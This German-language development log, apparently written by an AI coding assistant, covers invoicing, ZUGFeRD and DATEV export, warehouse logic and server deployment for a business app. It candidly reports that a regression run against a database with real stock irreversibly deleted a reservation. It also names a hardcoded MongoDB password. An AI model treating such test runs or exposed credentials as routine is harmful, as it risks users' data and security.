- **Wunsch:** „In den Rechnungspositionen die Klischeekosten haben. Wenn ich die bearbeitet habe oder welche vorhanden sind, wird das nicht in ‚Gesamt' oder ‚Summe' hinzugerechnet. Den Positionsabgleich brauche ich an sich nicht."
- **Vorher:** Die Rechnungspositionen kannten Menge, Preis/1000 und Gesamt, aber keine Klischeekosten. `prefill-from-orders` übernahm sie nicht aus der Bestellposition, und `PUT …/positions` hätte sie ohnehin verworfen (die Validierung baut jedes Feld einzeln auf). Eine Bestellung mit Klischee ließ sich damit nie gegen die Rechnung halten.
- **Klischee je Position:** `prefill-from-orders` legt `cliche_costs` als **effektiven** Betrag ab (Grundbetrag × Faktor der Farbanzahl über `calculate_item_cliche`), dazu `cliche_factor` für den Tooltip. Bewusst nicht der Grundbetrag: auf der Rechnungsposition steht, was der Lieferant berechnet. `PUT …/positions` persistiert `cliche_costs` und `cliche_factor`, ein von Hand eingetragener Betrag bleibt also erhalten.
- **Wo die Zahl mitzählt — der eigentliche Punkt der Meldung:** `total_price` bleibt der reine **Warenwert** (Menge/1000 × Preis), das Klischee steht als eigene Spalte daneben; addiert wird erst in der **Anzeige**: Zeilen-„Gesamt" = Warenwert + Klischee, die Fußzeile „Summe" ist die Summe daraus. Damit steht dieselbe Zahl in Zeile und Summe, und `total_price` kann nicht doppelt zählen — dieselbe Trennung wie in `utils/pricing.py::recalculate_totals`, wo Klischee neben `calculate_item_total` in den Nettobetrag geht. Ein erster Anlauf hatte Klischee nur in einer Extrazeile „Rechnungsbetrag (netto)" aufaddiert und Zeile wie Summe beim Warenwert gelassen — genau das war gemeint mit „wird nicht hinzugerechnet".
- **Positionsabgleich komplett entfernt** (Wunsch): Frontend `MatchingPanel`, Abgleich-Button, Status-Badge und der zugehörige State; Backend `GET /incoming-invoices/{id}/matching` samt Feld `matching_status`; die beiden Testdateien `test_incoming_invoice_matching.py` und `test_incoming_invoice_matching_enhanced.py`. Für das tote Feld in bestehenden Dokumenten gibt es `backend/scripts/migrate_drop_incoming_invoice_matching_status.py` (idempotent, gegen die Docker-DB gelaufen: 1 von 1 bereinigt, zweiter Lauf meldet „keine Änderung"). `matched_order_id`/`matched_item_index` bleiben auf den Positionen — sie sind die Herkunftsspur zur Bestellposition und standen schon vorher dort.
- **Nebenbefund im selben Loop behoben:** `matched_item_index` kam aus `order.get("items", []).index(item)`. `list.index` vergleicht auf Gleichheit, nicht auf Identität — zwei inhaltsgleiche Bestellpositionen (dieselbe Variante zweimal) bekamen beide den Index der ersten. Jetzt der Schleifenindex.
- **Zwischenstand, der wieder rausflog:** Auf die erste Formulierung des Wunsches hin hatte ich zusätzlich die Summen der zugeordneten Bestellungen (`goods_total`/`cliche_total`/`total_amount` per `_enrich_order_refs` beim Lesen) als Tabelle im aufgeklappten Bereich gezeigt und eine Spalte „Bestellung" in die Positionen gesetzt. Beides ist auf Rückfrage entfallen — die Zuordnung steht wieder als schlichte Chips (Nummer + Lieferant) da. Notiert, weil der Endpunkt-Aufbau dafür im Git-Verlauf steht und nicht versehentlich wiederbelebt werden soll.
- **Betroffene Dateien:** `backend/routes/invoices.py`, `frontend/src/components/accounting/IncomingInvoicesTab.js`, neu `backend/tests/test_incoming_invoice_cliche.py`, neu `backend/scripts/migrate_drop_incoming_invoice_matching_status.py`, gelöscht `backend/tests/test_incoming_invoice_matching*.py`.
- **Verifikation:** 5 Tests — Prefill liefert Klischee und Faktor (0 für Positionen ohne) und lässt `total_price` beim Warenwert, Speichern behält den Wert, ein handerfasster Betrag überlebt ohne Prefill, Waren + Klischee der Rechnung = `total_amount` der Bestellung, Positionen ohne Klischee bleiben bei 0. **5 passed.** Am echten Datensatz gegengeprüft: Position mit 89,00 € Klischee ergibt Zeile 969,00 € und Summe 1.069,33 €. `npx craco build` grün, `no-undef` 0 Fehler, `/matching` ist aus der `openapi.json` verschwunden.
- **Der Test legt bewusst keinen Kunden/Lieferanten an**, sondern nimmt vorhandene: deren Nummernkreise zählen Dokumente (`count + 1`), ein wieder gelöschter Testdatensatz risse eine Lücke und der nächste echte Anlagevorgang liefe in einen Duplicate-Key. Bestellnummern zählen `max + 1`, die Testbestellung darf deshalb weg. Die Artikel-IDs der Testpositionen zeigen ins Leere, damit `_auto_link_articles` keine Varianten in den Stammdaten erzeugt.

### E-Rechnung auf ZUGFeRD reduziert + DATEV-Export – COMPLETED 2026-08-12
- **Auftrag:** „Da ich nur B2B-Rechnungen erstelle, brauche ich nur ZUGFeRD. XRechnung brauche ich nicht. Außerdem würde ich gerne einen DATEV-Export ermöglichen, wo alles drin ist, was ich dafür brauche. Bitte geh auch die ZUGFeRD-Funktion durch, ob es passt."
- **Abgestimmt (AskUserQuestion):** ZUGFeRD **ersetzt** das normale Rechnungs-PDF (Download *und* E-Mail-Anhang); DATEV umfasst Ausgangsrechnungen+Storno, Gutschriften, Eingangsrechnungen und eine Debitorenliste; Kontenrahmen **SKR03 als Vorbelegung** (frei änderbar, der Steuerberater entscheidet); Debitoren-/Kreditorenkonten als eigenes Feld, beim Export fortlaufend vergeben und **fest gespeichert**.

#### Teil 1 — Die Durchsicht: fünf Fehler, die ZUGFeRD unbrauchbar machten
1. **Klischeekosten fehlten in der XML.** Das PDF rendert sie als eigene Position und addiert sie auf den Nettobetrag (`pdf_service.py`), `build_xml` summierte nur `total_price`. Jede Rechnung mit Klischee zeigte im PDF einen anderen Betrag als in der eingebetteten XML — und die XML ist das führende Dokument.
2. **Der Einzelpreis wurde kaputtgerundet.** `price_per_1000 / 1000` auf zwei Nachkommastellen: 88,00 €/1000 wurde zu 0,09 €, bei 10.000 Stück also 900,00 € statt 880,00 €. Jetzt steht der Preis je 1.000 mit `ram:BasisQuantity` = 1000 in der XML — genau der dafür vorgesehene Mechanismus.
3. **19 % waren an drei Stellen hartcodiert** (`templates/invoice.py` als Text, `pdf_service` als `* 0.19`, XML `CategoryCode` immer `S`), obwohl das Rechnungsformular 0/7/19 % je Position zulässt und in den Stammdaten ein NL-Kunde mit USt-ID und ein TR-Kunde mit `is_vat_free` stehen. Beide bekamen 19 % ausgewiesen — auf dem Papier und in der XML.
4. **Der Firmenname des Käufers fehlte:** `customer.get("company_name")` traf nie zu, das Modell führt `company`. Im `BuyerTradeParty` stand der Name der Kontaktperson.
5. **Die Datei war technisch kein ZUGFeRD**, sondern ein normales PDF mit Anhang: kein PDF/A-3, kein `/AFRelationship`, kein `/AF`-Katalogeintrag, kein XMP-Extension-Schema. Strenge Empfänger erkennen so etwas nicht als E-Rechnung.
- **Nebenbefunde mitbehoben:** Gutschrift-PDFs zeigten in **jeder** Zeile 0,00 € — sie lasen `net_amount`/`tax_amount`, also Pydantic-**Properties**, die nie im gespeicherten Dokument stehen. Das Rechnungs-PDF schrieb Beträge als einziges Dokument im System englisch („3,300.00 EUR"). `_country_to_iso` kannte 7 Länder und machte aus allem anderen stillschweigend „DE" — genau der Fall, der eine Steuerbefreiung kippt.

#### Teil 2 — Wie es jetzt gebaut ist
- **Eine Rechenstelle statt vier:** `utils/pricing.document_lines` (Position + Klischeezeile) und `utils/tax.document_totals` (Summen je Steuersatz). PDF, ZUGFeRD-XML, Rechnungsliste und DATEV ziehen daraus.
- **Steuerfälle in `utils/tax.py`** (neu): `is_vat_free` entscheidet **ob** steuerfrei, das Land der Rechnungsanschrift **welche** Befreiung (`K` innergemeinschaftlich · `G` Ausfuhr · `E` sonstige), inklusive `ExemptionReason` in XML und PDF. Bewusst **keine** Automatik über die USt-ID: ein EU-Kunde ohne `is_vat_free` wird weiter mit Steuer berechnet — das steht so in seinen Stammdaten. Auffälligkeiten meldet `tax_hints`, ohne Beträge anzufassen. Unbekanntes Land → Validierungsfehler statt „DE".
- **PDF/A-3 ohne neue Abhängigkeit:** WeasyPrint 66 kann `pdf_variant='pdf/a-3b'` und setzt über `Attachment(relationship='Data')` `/AFRelationship` **und** `/AF`. Das Factur-X-XMP hängt `_wrap_rdf_generator` an — der XMP-Generator ist in `DocumentMetadata.generate_rdf_metadata` austauschbar. Ein `finisher` entdoppelt danach `/AF`, weil WeasyPrint jeden Anhang zweimal einträgt. **PyPDF2 wird produktiv nicht mehr gebraucht**, bleibt aber in `requirements.txt`: die Strukturprüfung im Test braucht einen PDF-Parser.
- **Ein Weg statt drei:** `GET /invoices/{id}/pdf` *ist* die E-Rechnung, `send-email` hängt sie an. `/einvoice/{format}`, `/einvoice-formats` und der Stub `/einvoice-upload` sind weg, ebenso `EInvoiceModal` und das Flag `e_invoice_generated`.
- **Wenn Stammdaten fehlen** (heute: keine USt-ID, keine IBAN in den Firmendaten): der Download liefert das gewohnte PDF ohne XML (`X-EInvoice-Status: plain`), der **E-Mail-Versand bricht mit 422 ab** — eine Rechnung soll nicht unbemerkt ohne E-Rechnung beim Kunden landen. Damit das niemand erst beim Versand merkt, liefert `GET /invoices` je Rechnung `einvoice_ready` + `einvoice_errors` (ein Batch-Query über die Kunden, kein N+1) und die Liste zeigt ein Warn-Badge.

#### Teil 3 — DATEV
- **`services/datev_service.py`** (neu, ohne DB): EXTF-Buchungsstapel, Format 700, Kategorie 21, Formatversion 13, **125 Spalten**, Windows-1252, CRLF, Beträge mit Dezimalkomma. Zeichen außerhalb cp1252 werden zerlegt statt zu Fragezeichen — „Özdemir Plastik A.Ş." wird „…A.S.".
- **`routes/datev.py`** (neu): `/datev/preview` (Buchungen, Summen, Warnungen — vor dem Download), `/datev/buchungsstapel`, `/datev/debitoren`. Gebucht wird **brutto je Steuerfall**, damit jeder Satz auf sein eigenes Erlöskonto läuft.
- **`routes/helpers/datev.py`** (neu): Konfiguration aus `business_rules.datev` mit SKR03-Vorbelegung (SKR04 umschaltbar) und `ensure_accounts`, das fehlende Konten vergibt **und speichert** — der Steuerberater führt die offenen Posten je Konto, eine wechselnde Nummer wäre wertlos.
- **Neue Stammdatenfelder:** `datev_debitor_account` am Kunden, `datev_kreditor_account` am Lieferanten, beide im Formular. Vorab-Vergabe über `backend/scripts/migrate_datev_accounts.py` (idempotent, mit `--dry-run`).
- **Eingangsrechnungen** trugen nur Datei, Positionen und Notiz. Für eine Kreditorenbuchung fehlten Belegdatum, Rechnungsnummer des Lieferanten, Lieferant, Steuersatz und Beträge — jetzt im Upload-Dialog und im Bearbeiten-Formular, Netto aus den Positionen (inkl. Klischee) vorbelegt, Brutto folgt Netto × Steuersatz, beides überschreibbar. Ohne diese Angaben bleibt die Rechnung mit Hinweis aus dem Stapel, statt falsch gebucht zu werden.
- **Doppelbuchungs-Schutz:** `datev_exported_at` je Beleg, Standardfilter der Vorschau „nur noch nicht exportierte".
- **Zeitraum nur innerhalb eines Kalenderjahres** (sonst 400): das DATEV-Belegdatum ist `TTMM`, das Jahr steht nur im Kopf der Datei.
- **Bewusst keine EXTF-Stammdatendatei für Debitoren:** deren 243 Spalten müssten exakt getroffen werden. Stattdessen eine sprechende CSV (Konto, Name, Anschrift, USt-ID, Zahlungsbedingung).
- **Betroffene Dateien:** neu `backend/utils/tax.py`, `backend/utils/format.py`, `backend/services/datev_service.py`, `backend/routes/datev.py`, `backend/routes/helpers/datev.py`, `backend/scripts/migrate_datev_accounts.py`, `frontend/src/components/accounting/DatevExportTab.js`, `backend/tests/test_zugferd.py`, `backend/tests/test_datev_export.py`; geändert `backend/einvoice_generator.py`, `backend/routes/invoices.py`, `backend/utils/pricing.py`, `backend/services/pdf_service.py`, `backend/services/templates/invoice.py`, `backend/models/{invoice,customer,supplier}.py`, `backend/routes/main_router.py`, `backend/routes/helpers/__init__.py`, `frontend/src/components/accounting/{OutgoingInvoicesTab,IncomingInvoicesTab}.js`, `AccountingPage.js`, `settings/BusinessRulesPage.js`, `customer-detail/CustomerSettingsSection.js`, `SupplierDetailPage.js`, `CLAUDE.md`; gelöscht `frontend/src/components/accounting/modals/EInvoiceModal.js`.
- **Verifikation:** 30 neue Tests — `test_zugferd.py` (15): Klischee als eigene XML-Position, Preisbasis 1000, drei Steuerfälle mit Kategorie und Befreiungsgrund, Käufer-Firmenname, TypeCodes 380/381/384, PDF/A-3-Struktur (OutputIntent, genau **ein** `/AF`-Eintrag, `factur-x.xml` mit `/AFRelationship /Data`), XMP mit `pdfaid part=3` und Extension-Schema. `test_datev_export.py` (15): Spaltenzahl 125, Kopfzeile mit Berater/Mandant/Zeitraum, Pflichtfelder der Buchungszeile, S/H je Belegart, Betrag immer positiv, Festschreibung, EU-USt-ID, cp1252-Umlaute, plus Integrationstests gegen die laufende API. Mit den angrenzenden Suiten **63 passed** (die zwei PDF-Tests überspringen sich lokal — WeasyPrint findet unter Windows keine passende Pango-Bibliothek —, im Container **15 passed**).
- **End-to-end an echten Daten gegengeprüft** (nur lesend, Firmendaten nur im Speicher ergänzt): Rechnung mit Klischee (150,00 € × Faktor 2) an den NL-Kunden als steuerfrei — PDF zeigt Netto 3.300,00 €, Steuer 0,00 €, Endbetrag 3.300,00 € samt Befreiungstext, die eingebettete XML dieselben Zahlen mit `CategoryCode` K und `VATEX-EU-IC`. DATEV-Stapel über das Jahr: 45 Zeilen, Kopfzeile mit Zeitraum, Buchungszeilen mit 125 Feldern, Belegdatum `1008`, Betrag `3570,00`.
- **Offen, dem Nutzer gesagt:** Die 125 Spaltennamen ließen sich offline nicht gegen die DATEV-Vorgabe prüfen — der erste Import beim Steuerberater sollte ein Testimport sein; die Liste steht an genau einer Stelle (`BOOKING_COLUMNS`). Ebenso fehlt eine XSD-Validierung der XML: das Factur-X-Schema liegt nicht im Repo und es gab keinen Netzzugriff.
- **Stolperstein:** Die Gutschrift-Testsuiten (`test_credit_notes.py`, `test_credit_note_items.py`) räumen nicht auf und haben beim Regressionslauf 42 Gutschriften und 2 Rechnungen in der DB hinterlassen. Die Rechnungen sind gelöscht; für Gutschriften gibt es **keinen DELETE-Endpunkt**, sie müssen direkt in Mongo entfernt werden.

#### Nachtrag 2026-08-12: Testdaten entfernt, USt-IdNr. am Lieferanten
- **Die 42 Test-Gutschriften sind weg** (GS-2026-00001…00042, angelegt 07:57–07:58 durch `test_credit_notes.py` / `test_credit_note_items.py`). Vorher gesichert, danach gegengeprüft: 0 Gutschriften, 1 Rechnung, DATEV-Vorschau wieder bei einer Buchung. Weil es **keinen DELETE-Endpunkt für Gutschriften** gibt, musste das direkt in Mongo passieren — der Nutzer hat es freigegeben. Der Nummernkreis zählt Dokumente, startet also wieder bei GS-2026-00001; da keine Gutschrift übrig ist, entsteht keine Kollision.
- **Lieferanten haben jetzt `vat_id`** (`models/supplier.py` in `Supplier` und `SupplierCreate`, Feld in den Grunddaten von `SupplierDetailPage.js` neben der Lieferantennummer). Damit ist der innergemeinschaftliche Erwerb belegbar und ein Kreditoren-Stammdatenexport später möglich — bisher war das der Grund, warum es ihn nicht gibt. Round-trip über `PUT /api/suppliers/{id}` geprüft und der Testwert wieder entfernt.

### Das eigene Lager ist von Anfang an da – Checkbox entfernt – COMPLETED 2026-08-12
- **Wunsch:** „Ich möchte nicht erst einen Kunden mit der Lager-Checkbox anlegen, sondern dass von Anfang an ein Lager da ist, genauso wie beim Muster. Dann brauchen wir die Checkbox bei der Kundenerstellung nicht." Auf Rückfrage ergänzt: „Ich will das Lager trotzdem z. B. bei Anfragen als Kunde auswählen können, damit ich direkt Produkte ins Lager bestellen kann."
- **Entscheidend für den Zuschnitt:** Weil das Lager auswählbar bleiben muss, scheidet der Weg „ganz ohne Kundendatensatz" (Kennzeichen an den `packing_items`) aus. Der Datensatz bleibt — er wird nur nicht mehr von Hand angelegt.
- **`services/logistics_service.ensure_warehouse_customer`** (neu) ist die einzige Stelle, die den Lager-Kunden erzeugt: idempotent, übernimmt einen vorhandenen unverändert (an seiner ID hängt der Bestand). Aufgerufen beim **Start** (`server.py`) und an allen sechs Stellen, die das Lager brauchen — Split „Lagerware", FIFO-Auslagerung, Bestandskorrektur, Bestands-Aggregation, Packlisten-Filter, Dashboard-Kachel. Die Meldung „Kein Lager-Kunde definiert" kann damit nicht mehr auftreten.
- **Kundennummer `LAGER`** statt aus dem `K-`-Kreis: der zählt Dokumente (`generate_customer_number`), eine gezogene Nummer für einen internen Datensatz verschöbe alle folgenden. Name auf einem frischen System: `<Firmenname> Lager`, sonst „Eigenes Lager".
- **Das Kennzeichen ist jetzt dicht** (`routes/customers._protect_warehouse_flag`): über die API weder setzbar (sonst gäbe es zwei Lager und der Bestand hinge an zwei IDs) noch verlierbar. Letzteres war der gefährlichere Fall: das Formular schickt `is_internal_warehouse` nicht mehr mit, ein simples „Speichern" am Lager-Kunden hätte die Markierung stillschweigend gelöscht und den gesamten Bestand unauffindbar gemacht. Dazu Löschschutz in `delete_customer` und `bulk_delete_customers`.
- **Frontend:** Checkbox „Eigenes Lager (Lagerware-Kunde)" raus (`customer-detail/CustomerSettingsSection.js`, `useCustomerDetail.js`); in der Kundenliste trägt das Lager stattdessen das Kennzeichen „Eigenes Lager" (`CustomersPage.js`), damit man den Systemdatensatz erkennt und trotzdem in Anfragen auswählen kann.
- **Betroffene Dateien:** `backend/services/logistics_service.py`, `backend/server.py`, `backend/routes/{customers,dashboard,logistics}.py`, `frontend/src/components/CustomersPage.js`, `frontend/src/components/customer-detail/{CustomerSettingsSection,useCustomerDetail}.js`, `backend/tests/{test_internal_warehouse,test_lager_pick,test_split_off}.py`, `CLAUDE.md` (§5.5a).
- **Verifikation:** `test_internal_warehouse.py` neu geschrieben (9 Tests: Lager existiert immer, taucht in der Kundenliste auf, Kennzeichen nicht setzbar, überlebt das Bearbeiten, nicht löschbar, Bestandsaggregation, `versendet` kein Bestand, Referenz/Historie, Split-Reroute). Zusammen mit `test_lager_pick.py`, `test_split_off.py`, `test_samples.py` und `test_sample_from_packing_item.py` **74 passed**. Zusätzlich auf einer Wegwerf-Datenbank geprüft, dass ein frisches System das Lager selbst anlegt und ein zweiter Aufruf dieselbe ID liefert.

#### Dabei ist Bestand verloren gegangen — und die Ursache ist entschärft
- **Was passiert ist:** `test_lager_pick.py` löschte in einer `autouse`-Fixture vor **und** nach jedem Test *alle* Positionen des Lager-Kunden und den Kunden gleich mit. Auf der Entwicklungs-DB mit echtem Bestand hat der Regressionslauf damit die vorhandene **geplante Auslagerung (1 Artikel, 10.000 Stk. reserviert)** gelöscht. Nicht wiederherstellbar; der übrige Bestand (25 Positionen anderer Kunden) ist unberührt.
- **Die Falle war älter als diese Änderung** — die Fixture räumte schon vorher jedes existierende Lager ab. Vorher fiel es nur nicht auf, weil sie den Lager-Kunden anschließend selbst neu anlegte.
- **Behoben:** Beide Lager-Suiten legen kein eigenes Lager mehr an, sondern nutzen das systemweite, und räumen nur noch Positionen mit Test-Artikel-ID (`art-…`) auf — echte Artikel tragen UUIDs. `test_lager_pick` vergibt seinen Testkunden außerdem explizite Nummern (`TMP-…`) und löscht sie hinterher, damit der zählende Nummernkreis keine Lücke bekommt. `test_split_off` räumt seine `SPLITOFF_ART`-Positionen weg, die sich bis dahin im Lagerbestand ansammelten.
- **Ebenfalls aufgeräumt:** 47 Testpositionen und 32 Testkunden, die dieser Lauf hinterlassen hatte.

### Server-Deployment für die Kundenpräsentation – COMPLETED 2026-08-12
- **Anlass:** „Könnte ich den Zwischenstand einmal auf meinem Linux-Server hochladen, um es einmal dem Kunden zu präsentieren und später noch weiter daran weiterarbeiten?" Gebraucht wurde ein ausrollbares Setup plus Schritt-für-Schritt-Anleitung, ohne das lokale Entwicklungs-Compose anzufassen.
- **Warum nicht `docker-compose.prod.yml`:** Die Datei ist nicht verwendbar. Sie verweist auf `backend/Dockerfile.prod`, `frontend/Dockerfile.prod`, `nginx/nginx.prod.conf` und ein `./backup/`-Verzeichnis — **keines davon existiert im Repo**. Auch die nginx-Service-Definition in `docker-compose.yml` läuft ins Leere: sie mountet `./nginx/nginx.conf`, dort liegt aber nur `nginx.conf.docker-compose-only` (und deren Upstream zeigt zudem auf `frontend:80`, während der Container auf 3000 lauscht).
- **Stattdessen `docker-compose.server.yml`** (neu, Repo-Root): Mongo ohne veröffentlichten Port, Backend ohne `--reload` und ohne Bind-Mount, Frontend als statischer Build, **Caddy** als einziger Einstiegspunkt mit automatischem Let's-Encrypt-Zertifikat (`deploy/Caddyfile`). Caddy routet `/api/*` direkt ans Backend und alles andere ans Frontend — der `/api`-Block in `frontend/nginx.conf` zeigt auf `127.0.0.1:8001` **innerhalb des Frontend-Containers** und liefe ins Leere, wird so aber nie erreicht. Der Build-Arg `REACT_APP_BACKEND_URL` ist bewusst leer: `utils/apiClient.js` nimmt im Produktionsbuild ohnehin immer das relative `/api`.
- **Volume-Falle im Backend-Image behoben:** `routes/invoices.py` und `routes/logistics.py` legen ihre Upload-Verzeichnisse beim Import per `os.makedirs` an — als `appuser`. Hängt man ein benanntes Volume auf `/app/uploads`, ohne dass der Pfad im Image existiert (die `.dockerignore` schließt `uploads/` aus), gehört der Mountpoint root und der Import stirbt mit `PermissionError`. `backend/Dockerfile` legt beide Pfade jetzt vor dem `chown` an, damit Docker Inhalt **und** Eigentümer ins frische Volume übernimmt. Für die lokale Entwicklung folgenlos — dort überdeckt der Bind-Mount `./backend:/app` alles.
- **`RESEND_API_KEY` bleibt auf dem Demo-Server leer.** Resend verschickt echt; ein Klick auf „Angebot senden" ginge an die echte Kundenadresse im Datensatz. Ohne Key meldet `email_service.send_email` sauber `RESEND_API_KEY not configured` und schickt nichts.
- **Betroffene Dateien:** neu `docker-compose.server.yml`, `deploy/Caddyfile`, `deploy/server.env.example`, `deploy/README-Server.md`; geändert `backend/Dockerfile`, `.gitignore` (Negation `!deploy/server.env.example`, sonst hätte `*.env.*` die Vorlage verschluckt).
- **Verifikation:** `docker compose -f docker-compose.server.yml config` fehlerfrei, `caddy validate` grün für beide Betriebsarten (Domain → Auto-HTTPS mit HTTP→HTTPS-Redirect, `:80` → reines HTTP ohne Domain), Backend-Image mit der Dockerfile-Änderung gebaut. **Nicht verifiziert**, weil kein Server zur Hand: der komplette Durchlauf auf echter Hardware inklusive Zertifikatsausstellung.

### Erstes Server-Deployment: drei Fallstricke live behoben – COMPLETED 2026-08-12
- **Symptom:** Nach dem ersten `docker compose -f docker-compose.server.yml ... up`
  meldete der Nutzer „Sehe die Webseite auf Port 3000, kann aber keinen User
  eingeben" und „Domain nicht erreichbar".
- **Ursache 1 — Dev-Stack lief parallel:** `docker ps` zeigte Container mit den
  Namen aus dem alten `docker-compose.yml` (`business_central_*`), nicht die
  aus `docker-compose.server.yml` (`wawi_*`) — der Dev-Stack war nie gestoppt
  worden. Ohne Caddy davor proxied das eingebaute nginx im Frontend-Container
  `/api/` auf `127.0.0.1:8001`, also sich selbst — dort läuft kein Backend.
  Direkter Zugriff auf `:3000` traf also den funktionslosen Proxy. Fix:
  `docker compose down` (ohne `-f`, alter Stack) vor dem Server-Stack.
- **Ursache 2 — Docker-DNS kaputt durch systemd-resolved:** Caddy scheiterte an
  der Zertifikatsausstellung mit `lookup ... on 127.0.0.53:53: connection
  refused`. Der Host nutzt `systemd-resolved`, dessen Stub-Resolver
  `127.0.0.53` landet unverändert in `/etc/resolv.conf` und darüber in jedem
  Container — dort zeigt die Adresse aber ins Leere (eigener
  Netzwerk-Namespace). Kein Bug im Caddyfile, ein bekannter
  Docker+systemd-resolved-Konflikt. Fix: `/etc/docker/daemon.json` mit
  `{"dns": ["1.1.1.1", "8.8.8.8"]}`, `systemctl restart docker`, betroffene
  Container mit `--force-recreate` neu erzeugen (ein `restart` schreibt die
  `resolv.conf` eines Containers nicht neu).
- **Ursache 3 (verdeckt, vor Datenverlust abgefangen):** `docker-compose.yml`
  und `docker-compose.server.yml` teilen sich denselben Projektnamen `wawi`
  und damit dasselbe Mongo-Datenvolume. Der Dev-Stack hatte es zuerst mit dem
  fest im Repo stehenden Passwort `business_central_2024` initialisiert — ein
  abweichendes `MONGO_PASSWORD` in `deploy/server.env` hätte beim Hochfahren
  des Server-Stacks zu fehlschlagender Mongo-Auth geführt (Mongo übernimmt ein
  geändertes Root-Passwort nur beim allerersten Init eines leeren
  Datenordners). Vor dem Fix abgefragt, ob schon echte Daten drinstehen —
  waren noch keine (erster Login stand ja noch aus) — deshalb `docker volume
  rm wawi_mongodb_data` statt Passwort-Rotation in der laufenden Mongo.
- **Betroffene Dateien:** `deploy/README-Server.md` (Troubleshooting-Tabelle um
  alle drei Fälle ergänzt, Warnhinweis vor Schritt 5 „Starten").
- **Verifikation:** Nutzer bestätigt — Login und Zertifikat funktionieren.

### Angebot direkt anlegen, ohne vorherige Anfrage – COMPLETED 2026-08-14
- **Wunsch:** „Ich würde jetzt gerne ermöglichen, dass man aus Verkauf/Angebot ein Angebot erstellen kann, ohne vorher eine Anfrage zu machen. Genau dann muss man halt alle Informationen, die man dafür braucht, einmal dort eingeben können und das dann halt weiter benutzt werden im weiteren Prozess."
- **Zuschnitt (per Rückfrage bestätigt):** voller Erfassungsumfang inklusive Staffel-Varianten mit EK/VK, inline auf `/sales/quotes` (Muster der Anfragenseite), **nur Neuanlage** — bestehende Angebote werden weiter auf der Detailseite bearbeitet.
- **Ausgangslage:** Angebote entstanden ausschließlich per Konvertierung (`sales.py::convert_inquiry_to_quote`, `purchase.py::convert_purchase_inquiry_to_sales_quote` und der Schatten-Quote des Produktionsplan-Quick-Create). Ein `POST /sales-quotes` gab es nicht, `SalesQuoteCreate` war toter Code, und die Angebotsliste sagte im Leerzustand ausdrücklich „Erstellen Sie Angebote aus Verkaufs- oder Einkaufsanfragen".
- **Warum kein Schatten-Beleg:** Kein Folgeschritt greift auf `sales_inquiries` zu — `approve`, PDF, E-Mail, `convert-to-confirmation` und `convert-to-purchase-order` kommen ohne Anfrage aus. Es genügt, das Angebot vollständig zu befüllen. Die Projektnummer zieht der neue Endpunkt selbst über `generate_project_number()`, sonst fehlte das Angebot in `GET /project/{n}/documents` und die Folgebelege erbten nichts.
- **`prepare_inquiry_for_mongo` ist für Angebote die falsche Funktion.** Sie ruft `deduplicate_inquiry_items`, das zwei Positionen mit gleichem Fingerprint zusammenführt. Im Angebot ist „gleiche Spezifikation, andere Menge oder anderer Lieferant" ein legitimer Zwei-Positionen-Fall — die zweite Position samt EK/VK wäre stillschweigend verschwunden. Herausgelöst wurde deshalb nur die ID-Vergabe als `helpers/inquiries.ensure_item_ids`, die `prepare_inquiry_for_mongo` jetzt ebenfalls benutzt.
- **`price_per_1000` ist im Angebot der VK.** `utils/pricing.calculate_item_total` rechnet ohne Varianten `price_per_1000 × Menge / 1000` als Warenwert; `purchase.py:2017` setzt dort bewusst den EK ein (`ek_price if ek_price else vk_price`). Dieses Vorbild wurde **nicht** kopiert — sonst stünde der Einkaufspreis als Kundenpreis im PDF. Der Einkauf läuft über `purchase_price_per_1000`.
- **Gemeinsamer Item-Bauer `sales.py::build_quote_item`** statt einer dritten Kopie der Feldliste: `convert_inquiry_to_quote` nutzt ihn jetzt ebenfalls. Er normalisiert `unit_price`/`total_price`, reichert Varianten **und** Position mit `supplier_delivery_time_*` aus dem Lieferantenstamm an (bisher nur im EA-Pfad) und **spiegelt die Basis-Variante auf Positionsebene**, wo die Positionsfelder leer sind. Letzteres ist kein Schönheitsfehler: `convert-to-purchase-order` fällt auf die Positionsfelder zurück, wenn die Varianten-Auflösung nicht greift, und gruppiert die Bestellungen über `item.supplier_id`.
- **`_auto_link_articles` muss hier laufen.** Die beiden Konvertierungen rufen es nicht, weil die Anfrage die Artikel-Variante schon angelegt hat — ohne Anfrage gäbe es sonst nie eine.
- **Vorab-Validierung `SalesQuote(**doc)` vor dem `insert_one`:** eine unvollständige Position schlüge sonst erst beim Öffnen der Detailseite als 500 auf (dort hängt `response_model=SalesQuote`), nicht als sichtbarer Fehler beim Anlegen.
- **Transportkalkulation läuft bewusst nicht automatisch.** `_auto_calculate_transport` feuert einen Make.com-Webhook mit 2ⁿ−1 Gewichtskombinationen und liest `total_price` + `weight_per_1000`; beim handerfassten Angebot steht der VK oft erst nach der Variantenwahl fest. Die Detailseite hat den manuellen Transportrechner.
- **Frontend — Wiederverwendung statt Klon:** `InquiryPositionForm` ist rein präsentational und wird unverändert übernommen (neue Prop `showOrderImport`, die nur den RPT-/Bestellimport-Block ausblendet). `QuoteVariantsSection` wurde **nicht** auf ein `variants + onChange`-Interface umgebaut — sie hat zwei Betriebsmodi (Direkt-PUT bzw. `editForm` inklusive Belegsummen) und acht indexbasierte `data-testid`-Familien. Stattdessen ist sie jetzt ein Named Export und läuft im Formular im **Adapter-Modus**: `editing={true}`, `quote={{ status: 'draft' }}`, `editForm`/`setEditForm` = Formular-State. Deshalb ist der State ein Objekt `{ items, subtotal, tax_amount, total_amount }` und kein nacktes Positions-Array. Die Summenlogik wanderte aus `QuoteItemCard` nach `quote/quoteTotals.js`, damit beide Seiten dieselbe nutzen.
- **Drei Fallen beim Varianten-Lebenszyklus im Formular:** (1) `generateVariants` übernahm aus bestehenden Varianten **nicht** `selected_vk_per_1000` und `supplier_delivery_time_*` — jede Regeneration hätte die eingegebenen VK gelöscht (in `VariantsTable.js` ergänzt, für die Einkaufsanfrage ein No-Op). (2) Beim Tippen von „25000" durchläuft die Menge die Zwischenwerte 2, 25, 250 …; deshalb Debounce (600 ms) plus Orphan-Cache je Position, der EK/VK zu bereits gesehenen Kombinationen festhält. (3) `staffed_prices[].quantity` ist eine Zahl, `position.quantity` startet als String — ohne `Number()`-Normalisierung entstünden Duplikat-Varianten und die Basis-Zeile würde nie erkannt.
